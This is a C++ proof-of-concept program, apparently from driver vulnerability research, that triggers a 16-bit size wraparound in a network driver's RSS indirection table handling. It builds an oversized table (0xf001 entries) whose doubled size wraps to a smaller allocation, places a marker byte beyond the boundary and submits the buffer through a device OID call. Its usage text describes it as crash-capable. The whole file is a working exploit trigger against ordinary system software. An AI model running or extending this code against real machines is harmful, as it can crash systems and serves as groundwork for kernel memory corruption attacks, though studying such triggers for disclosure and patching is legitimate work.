// TABLEWRAP: the 16-bit RSS table size doubles for allocation, while the
// original 16-bit size drives the copy. This is a one-byte boundary marker.
#include "../common/intelpro.hpp"

#include <cwchar>

int wmain(int argc, wchar_t** argv) {
    if (argc != 3 || std::wcscmp(argv[1], L"--trigger") != 0) {
        std::puts("usage: tablewrap.exe --trigger <device-path>  (crash-capable)");
        return 2;
    }
    if (!intelpro::require_medium()) return 3;
    HANDLE device = intelpro::open_device(argv[2]);
    if (device == INVALID_HANDLE_VALUE) return 4;

    int result = 5;
    try {
        const auto baseline = intelpro::rss_baseline(device);
        constexpr WORD table_size = 0xf001;
        constexpr DWORD table_offset = 0x28;
        const DWORD key_offset = table_offset + table_size;
        std::vector<BYTE> p(key_offset + 40);
        std::memcpy(p.data(), baseline.data(), 0x28);
        intelpro::write<WORD>(p, 4, 0x000b);
        intelpro::write<WORD>(p, 0x0c, table_size);
        intelpro::write<DWORD>(p, 0x10, table_offset);
        intelpro::write<WORD>(p, 0x14, 40);
        intelpro::write<DWORD>(p, 0x18, key_offset);
        const DWORD old_key = intelpro::read<DWORD>(baseline, 0x18);
        std::memcpy(p.data() + key_offset, baseline.data() + old_key, 40);
        // Complete PROCESSOR_NUMBER entries remain zero/valid. This trailing
        // byte is outside them and landed at buffer+0xF000 in the observed run.
        p[table_offset + table_size - 1] = 0x5a;

        std::printf("TRIGGER|table=0x%04x|allocation_arg=0x%04x|last_byte=0x5a\n",
                    table_size, static_cast<unsigned>((2u * table_size) & 0xffffu));
        std::fflush(stdout);
        const auto r = intelpro::set(device, intelpro::kRssOid, p);
        intelpro::print_result("SET_RETURN", r);
        // The setter may have changed state even when its final status fails.
        const bool restored = intelpro::restore_rss(device, baseline);
        result = r.ok && restored ? 0 : 6;
    } catch (const std::exception& e) {
        std::printf("ERROR|%s\n", e.what());
    }
    CloseHandle(device);
    return result;
}
